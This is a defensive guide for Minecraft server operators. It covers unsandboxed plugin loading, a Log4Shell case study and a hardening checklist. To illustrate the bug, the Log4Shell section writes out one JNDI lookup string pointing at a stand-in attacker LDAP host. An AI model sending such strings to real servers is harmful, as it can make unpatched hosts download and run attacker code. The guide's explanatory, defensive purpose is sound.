# Minecraft Server Security: Plugin Loading, Log4Shell, and Hardening

This document explains how Spigot/Paper servers load code, walks through the
Log4Shell incident as a case study in how a logging bug became a full remote
code execution (RCE) vulnerability, and ends with a practical hardening
checklist. It is written for defenders and server operators. It contains no
exploit payloads, no working shellcode, and no C2 (command-and-control)
tooling — that kind of material isn't something to publish even for
"educational" framing, because the write-up and the weapon are the same
artifact. What's here is the conceptual and architectural knowledge you need
to secure a server and to understand incident reports intelligently.

---

## 1. How plugin loading actually works

A Spigot or Paper server is a Java process. Plugins are `.jar` files dropped
into the `plugins/` directory. When the server starts:

1. The server scans `plugins/` for `.jar` files.
2. For each jar, it reads `plugin.yml` (a manifest describing the plugin's
   main class, name, version, and declared dependencies).
3. It loads the plugin's main class using a **custom class loader**
   (`PluginClassLoader` in Bukkit/Spigot/Paper), then instantiates it and
   calls its `onEnable()` method.

**The critical security fact:** a loaded plugin is **not sandboxed**. It runs
inside the same JVM process as the server core, with the same OS-level
permissions as the user running the server. A plugin can:

- Read and write any file the server process's OS user can access
- Open arbitrary network sockets
- Call `Runtime.exec()` / `ProcessBuilder` to spawn OS commands
- Reflectively reach into other plugins' internals
- Modify or replace core server behavior via reflection or bytecode tricks

This means **"install a plugin" is operationally equivalent to "run arbitrary
code as the server user."** There is no permission model, no capability
restriction, no seccomp-style sandbox at the plugin layer. This is why plugin
provenance matters as much as — arguably more than — any in-game permission
system you configure afterward.

### Why this matters for RCE discussions

Whenever you read about a Minecraft server compromise, the attacker's
end goal is almost always to get a plugin (or equivalent: a mod, a
server.properties tweak, a RCON command) to execute on the host. Once that
happens, "the vulnerability" is irrelevant — the attacker now has whatever
the server process has. This is why hardening focuses heavily on **trust
boundaries**: what untrusted input can influence what gets loaded or
executed.

---

## 2. Case study: Log4Shell (CVE-2021-44228)

### What the bug was

Log4j 2 (versions 2.0–2.14.1) supported a feature in its message-formatting
layer called **JNDI message lookup substitution**. If a string being logged
contained a pattern like:

```
${jndi:ldap://attacker.example/a}
```

Log4j would interpret that as an instruction to perform a JNDI lookup against
the given LDAP (or RMI/DNS) URL, download a Java class definition from the
attacker's server, and **deserialize and execute it**.

The critical design flaw: this substitution happened on **any string passed
to a Log4j logger call**, not just on trusted configuration data. If
attacker-controlled text ever reached `log.info(someString)`, and that
string contained a JNDI pattern, the logger itself would trigger the lookup
— no explicit "eval" or "exec" call needed anywhere in the application code.

### Why Minecraft specifically was affected

Minecraft: Java Edition (and therefore Spigot/Paper, which are built on the
vanilla server) used Log4j for its logging. Several in-game text fields are
logged verbatim by default, including:

- **Chat messages** — the server logs what players say
- **Player usernames** — logged on join/leave
- **Server list ping / MOTD-adjacent fields** in some configurations

Security researchers (and shortly after, the public) found that simply
**sending a chat message** containing a `${jndi:...}` string, or connecting
with a crafted username, could trigger the logger's JNDI lookup — before any
plugin code, permission check, or game logic even ran. This made Minecraft
one of the most visible and easily reproduced real-world demonstrations of
Log4Shell, which is part of why it became the public case study for the
vulnerability's severity (CVSS 10.0).

### The exploitation chain, at a conceptual level

1. Attacker crafts a string containing a JNDI lookup pattern.
2. That string reaches the server in a field that gets logged (chat,
   username, etc.) before sanitization.
3. Log4j evaluates the embedded lookup, reaching out to an attacker-
   controlled LDAP/RMI server.
4. The attacker's server responds with a reference to a malicious Java
   class.
5. The vulnerable JVM deserializes/loads and executes that class — this
   is the RCE: now attacker code is running with the same privileges as the
   Minecraft server process.

No actual proof-of-concept payload, listener server code, or
deserialization gadget is reproduced here — that level of detail is not
appropriate to distribute, and it isn't needed to understand the lesson.

### Timeline and response (summarized)

- **Dec 9, 2021**: Vulnerability publicly disclosed; proof of exploitation
  against Minecraft chat was circulating within hours.
- **Dec 10, 2021**: Mojang published guidance and a patch
  (`log4j2.formatMsgNoLookups=true` workaround, then updated Log4j
  dependency).
- Subsequent CVEs (CVE-2021-45046, CVE-2021-45105, CVE-2021-44832) addressed
  incomplete initial fixes.
- The broader industry response took weeks, because Log4j was an indirect
  (transitive) dependency buried in thousands of unrelated products —
  illustrating why **dependency inventory** is itself a security control.

### The core lesson

Log4Shell wasn't a Minecraft-specific bug — Minecraft was just an unusually
visible and easy-to-reproduce instance of a library-level flaw. The deeper
lesson for server operators:

- **Logging is not a trust boundary.** Never assume data is "just going into
  a log file" and therefore safe to pass through unvalidated.
- **Transitive dependencies are part of your attack surface.** You didn't
  write Log4j, but you shipped it.
- **Defense in depth matters.** JVM flags, network egress restrictions, and
  prompt patching are all independent layers that could have blocked or
  limited this specific chain.

---

## 3. Hardening checklist

### JVM / runtime level
- [ ] Keep the server's JRE and the Log4j dependency (bundled in the server
      jar for Minecraft 1.18.1+) current. Never run a Minecraft server build
      from before the Log4j patch without the mitigation flag.
- [ ] Run with `-Dlog4j2.formatMsgNoLookups=true` as defense-in-depth even on
      patched versions (costs nothing, blocks an entire bug class).
- [ ] Run the server process as a **dedicated, unprivileged OS user** — never
      root/Administrator. This caps the blast radius of *any* RCE, not just
      Log4Shell-style ones.
- [ ] Use a JVM security manager or OS-level sandboxing (containers with
      dropped capabilities, seccomp profiles, AppArmor/SELinux policies) so
      that even full JVM compromise doesn't grant host-wide access.

### Network level
- [ ] **Restrict outbound connections** from the server host. Log4Shell (and
      most RCE chains) require the compromised process to reach out to an
      attacker-controlled server to fetch a payload. Egress filtering breaks
      this step even if the initial trigger succeeds.
- [ ] Put RCON behind a strong, unique password, bind it to localhost or a
      VPN-only interface, never expose it to the public internet.
- [ ] Firewall everything except the game port and (if needed) SSH from
      known IPs.

### Plugin supply chain
- [ ] Only install plugins from reputable sources (official SpigotMC,
      Hangar, verified GitHub releases with reproducible builds).
- [ ] Review plugin permissions/behavior before installing — remember
      plugins run unsandboxed (Section 1).
- [ ] Pin plugin versions; review changelogs before upgrading, don't
      auto-update blindly in production.
- [ ] Maintain a software bill of materials (SBOM) so that the next
      "Log4Shell-class" disclosure lets you grep your dependency list in
      minutes, not days.

### Application / permission level
- [ ] Every admin-capable command must call an explicit permission check
      (see `example-plugin/` for a concrete pattern) — never assume OP
      status is checked upstream.
- [ ] Validate and allowlist all command input; never pass raw player input
      into file paths, shell commands, or dynamic class loading.
- [ ] Log security-relevant actions (permission denials, admin command use,
      failed logins) to an **append-only, access-controlled** audit log,
      separate from general game logs.
- [ ] Rate-limit sensitive commands to blunt brute-force or spam-based
      abuse.

### Operational
- [ ] Maintain offline, versioned backups (world data + config) on a
      schedule, tested for restorability.
- [ ] Have an incident response plan: how do you detect compromise, how do
      you roll back, who do you notify (hosting provider, affected players).
- [ ] Subscribe to security advisories for PaperMC/Spigot and your plugin
      set so patches reach you same-day.

---

## Further reading

- Apache Log4j Security Vulnerabilities page (official advisories)
- PaperMC and SpigotMC official security announcements
- NVD entries: CVE-2021-44228, CVE-2021-45046, CVE-2021-45105, CVE-2021-44832
- See `docs/02-rce-concepts.md` for general RCE theory and legal practice
  resources (OWASP, picoCTF, HackTheBox, TryHackMe)
